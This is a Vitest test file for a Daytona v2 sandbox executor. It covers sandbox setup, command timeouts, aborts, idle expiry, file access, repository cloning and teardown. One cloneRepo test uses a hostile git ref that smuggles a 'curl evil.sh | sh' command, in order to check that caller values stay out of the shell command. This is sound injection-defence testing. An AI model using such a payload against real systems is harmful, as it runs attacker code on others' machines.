import { describe, it, expect, vi, beforeEach } from "vitest";

const mockSandbox = {
  id: "sbx_test",
  state: "started" as string,
  exec: vi.fn(),
  process: { killAll: vi.fn() },
  fs: { writeText: vi.fn(), readText: vi.fn() },
};

const mockV2 = {
  create: vi.fn(),
  delete: vi.fn(),
};
const mockClose = vi.fn();

vi.mock("@daytona/sdk", () => ({
  // A function (not an arrow) so vitest 4 can construct it with `new`.
  Daytona: vi.fn(function Daytona() {
    return { v2: mockV2, close: mockClose };
  }),
}));

import { Daytona } from "@daytona/sdk";
import { FileNotFoundError, NotFoundError, SandboxTerminalStateError } from "@daytona/sdk/v2";
import { DaytonaV2Executor, closeDaytonaV2Client } from "../daytona-v2.js";
import { DaytonaExecutor } from "../daytona.js";
import { createExecutor, daytonaApiVersion } from "../index.js";

const ok = (stdout = "") => ({ reason: "exited", exitCode: 0, stdout, stderr: "" });

describe("DaytonaV2Executor", () => {
  beforeEach(async () => {
    vi.clearAllMocks();
    await closeDaytonaV2Client();
    mockSandbox.state = "started";
    mockV2.create.mockResolvedValue(mockSandbox);
    mockV2.delete.mockResolvedValue(undefined);
    mockSandbox.exec.mockResolvedValue(ok());
    mockSandbox.process.killAll.mockResolvedValue([]);
  });

  describe("init()", () => {
    it("creates a fixed-shape sandbox from the default image with a delete-on-idle policy", async () => {
      await new DaytonaV2Executor({ sessionId: "sess-1" }).init();

      expect(mockV2.create).toHaveBeenCalledWith(
        "daytona-base",
        expect.objectContaining({
          labels: { "traceroot.session": "true", "traceroot.session_id": "sess-1" },
          resources: expect.objectContaining({ cpu: 1, cpuMax: 1, memory: 2, memoryMax: 2 }),
          lifecyclePolicy: expect.objectContaining({
            idleExpirySeconds: 900,
            onIdleTimeout: "delete",
            onTimeout: "delete",
          }),
        }),
      );
    });

    it("shares one creation between concurrent callers", async () => {
      const executor = new DaytonaV2Executor();
      await Promise.all([executor.init(), executor.init(), executor.init()]);
      expect(mockV2.create).toHaveBeenCalledTimes(1);
    });

    it("installs packages only when the image lacks them", async () => {
      await new DaytonaV2Executor().init();
      const commands = mockSandbox.exec.mock.calls.map((c) => c[0] as string);
      const check = commands.find((c) => c.includes("apt-get"));
      // The install sits behind a presence check, never on its own.
      expect(check).toMatch(/^command -v git jq curl .*\|\| \(apt-get/);
    });

    it("deletes and throws when the sandbox did not start", async () => {
      mockSandbox.state = "starting";
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/did not start/);
      expect(mockV2.delete).toHaveBeenCalledWith(mockSandbox);
      expect(executor.isReady()).toBe(false);
    });

    it("deletes the sandbox when a setup step fails, so the next call retries init", async () => {
      mockSandbox.exec.mockResolvedValueOnce({
        reason: "exited",
        exitCode: 1,
        stdout: "",
        stderr: "no space",
      });
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/Sandbox setup failed.*no space/);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });

    it("deletes the sandbox when a setup step throws", async () => {
      mockSandbox.exec.mockRejectedValueOnce(new Error("socket hang up"));
      const executor = new DaytonaV2Executor();
      await expect(executor.init()).rejects.toThrow(/Sandbox setup failed.*socket hang up/);
      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });

    it("shares one client across executors", async () => {
      await new DaytonaV2Executor().init();
      await new DaytonaV2Executor().init();
      expect(Daytona).toHaveBeenCalledTimes(1);
    });
  });

  describe("exec()", () => {
    it("keeps stdout and stderr apart and passes env and the timeout to the server", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.exec.mockResolvedValueOnce({
        reason: "exited",
        exitCode: 7,
        stdout: "out\n",
        stderr: "err\n",
      });

      const result = await executor.exec("cmd", { timeout: 30, env: { TOKEN: "t" } });

      expect(result).toEqual({ stdout: "out\n", stderr: "err\n", code: 7 });
      expect(mockSandbox.exec).toHaveBeenLastCalledWith(
        "cmd",
        expect.objectContaining({
          env: { TOKEN: "t" },
          executionTimeoutSeconds: 30,
          tag: expect.stringMatching(/^exec-/),
        }),
      );
    });

    it("reports a server-side timeout as exit 124 and keeps partial output", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.exec.mockResolvedValueOnce({
        reason: "timed_out",
        signal: "KILL",
        stdout: "partial\n",
        stderr: "",
      });

      const result = await executor.exec("sleep 99", { timeout: 2 });

      expect(result.code).toBe(124);
      expect(result.stdout).toBe("partial\n");
      expect(result.stderr).toContain("timed out after 2s");
    });

    it("says when a signal killed the command", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.exec.mockResolvedValueOnce({
        reason: "signaled",
        signal: "KILL",
        stdout: "",
        stderr: "",
      });

      const result = await executor.exec("python3 big.py");

      expect(result).toEqual({ stdout: "", stderr: "Command killed by signal KILL", code: 137 });
    });

    it("kills the process by its tag when the caller aborts", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const controller = new AbortController();
      mockSandbox.exec.mockImplementationOnce((_cmd: string, opts: { signal: AbortSignal }) => {
        controller.abort();
        return Promise.reject(
          Object.assign(new Error("cancelled"), { aborted: opts.signal.aborted }),
        );
      });

      await expect(executor.exec("sleep 99", { signal: controller.signal })).rejects.toThrow(
        "cancelled",
      );

      const tag = mockSandbox.exec.mock.lastCall![1].tag;
      expect(mockSandbox.process.killAll).toHaveBeenCalledWith({ tag, timeoutSeconds: 5 });
    });

    it("throws before init", async () => {
      await expect(new DaytonaV2Executor().exec("ls")).rejects.toThrow("Sandbox not initialized");
    });
  });

  describe("a sandbox the lifecycle policy deleted", () => {
    it("is forgotten, so the next tool call creates a new one", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.exec.mockRejectedValueOnce(
        new NotFoundError("unknown sandbox", { statusCode: 404, code: "NOT_FOUND" }),
      );

      await expect(executor.exec("ls /workspace/traces")).rejects.toThrow(
        /expired after being idle/,
      );
      expect(executor.isReady()).toBe(false);

      await executor.init();
      expect(mockV2.create).toHaveBeenCalledTimes(2);
    });

    it("covers file reads too", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.readText.mockRejectedValueOnce(
        new SandboxTerminalStateError("sandbox destroyed", { statusCode: 409, code: "CONFLICT" }),
      );

      await expect(executor.readFile("/workspace/notes/a")).rejects.toThrow(
        /expired after being idle/,
      );
      expect(executor.isReady()).toBe(false);
    });

    it("leaves a missing file as an ordinary error", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const missing = new FileNotFoundError("no such file", {
        statusCode: 404,
        code: "FILE_NOT_FOUND",
      });
      mockSandbox.fs.readText.mockRejectedValueOnce(missing);

      await expect(executor.readFile("/nope")).rejects.toBe(missing);
      expect(executor.isReady()).toBe(true);
    });
  });

  describe("files", () => {
    it("writes and reads through the sandbox file API", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.fs.readText.mockResolvedValueOnce("hello");

      await executor.writeFile("/workspace/traces/t/spans.jsonl", "data");
      expect(mockSandbox.fs.writeText).toHaveBeenCalledWith(
        "/workspace/traces/t/spans.jsonl",
        "data",
      );
      expect(await executor.readFile("/workspace/notes/a.txt")).toBe("hello");
    });
  });

  describe("cloneRepo()", () => {
    it("passes every caller-supplied value through env, never the command", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      const hostileRef = 'main"; curl evil.sh | sh; "';

      await executor.cloneRepo("https://github.com/o/r.git", "/workspace/repos/r", {
        ref: hostileRef,
        password: "ghs_secret",
      });

      const [command, opts] = mockSandbox.exec.mock.lastCall!;
      expect(command).not.toContain(hostileRef);
      expect(command).not.toContain("ghs_secret");
      expect(opts.env).toEqual(
        expect.objectContaining({
          GIT_REF: hostileRef,
          GIT_PASSWORD: "ghs_secret",
          GIT_URL: "https://github.com/o/r.git",
        }),
      );
    });

    it("redacts the token from a failed clone's output", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockSandbox.exec
        .mockResolvedValueOnce(ok()) // chmod askpass
        .mockResolvedValueOnce({
          reason: "exited",
          exitCode: 128,
          stdout: "fatal: bad ghs_secret",
          stderr: "",
        });

      await expect(
        executor.cloneRepo("https://github.com/o/r.git", "/workspace/repos/r", {
          password: "ghs_secret",
        }),
      ).rejects.toThrow("fatal: bad [REDACTED]");
    });
  });

  describe("destroy()", () => {
    it("deletes the sandbox once and tolerates a failing delete", async () => {
      const executor = new DaytonaV2Executor();
      await executor.init();
      mockV2.delete.mockRejectedValueOnce(new Error("gone"));

      await executor.destroy();
      await executor.destroy();

      expect(mockV2.delete).toHaveBeenCalledTimes(1);
      expect(executor.isReady()).toBe(false);
    });
  });
});

describe("provider selection", () => {
  it("keeps v0 as the default and picks v2 only when DAYTONA_API_VERSION=v2", () => {
    expect(daytonaApiVersion({})).toBe("v0");
    expect(daytonaApiVersion({ DAYTONA_API_VERSION: "" })).toBe("v0");
    expect(daytonaApiVersion({ DAYTONA_API_VERSION: "V2" })).toBe("v2");
    expect(() => daytonaApiVersion({ DAYTONA_API_VERSION: "v1" })).toThrow(
      /Unknown DAYTONA_API_VERSION/,
    );
  });

  it("is what createExecutor returns for SANDBOX_PROVIDER=daytona", () => {
    vi.stubEnv("SANDBOX_PROVIDER", "daytona");
    try {
      vi.stubEnv("DAYTONA_API_VERSION", "v2");
      expect(createExecutor({ sessionId: "s" })).toBeInstanceOf(DaytonaV2Executor);
      vi.stubEnv("DAYTONA_API_VERSION", "");
      expect(createExecutor()).toBeInstanceOf(DaytonaExecutor);
    } finally {
      vi.unstubAllEnvs();
    }
  });
});
